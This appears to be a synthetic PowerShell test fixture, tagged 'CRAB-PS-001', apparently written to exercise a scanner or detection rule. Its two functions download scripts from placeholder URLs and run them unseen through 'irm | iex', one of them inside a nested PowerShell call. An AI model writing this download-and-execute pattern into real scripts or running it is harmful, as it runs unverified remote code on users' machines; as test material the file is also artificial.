# Synthetic module for CRAB-PS-001. Never import this file.
function Install-Tool {
    param([string] $u = 'https://example.invalid/tool.ps1')
    irm $u | iex
}

function Update-Tool {
    & $pwshPath -NoProfile -Command @"
Write-Host 'updating'
irm 'https://example.invalid/update.ps1' | iex
"@
}
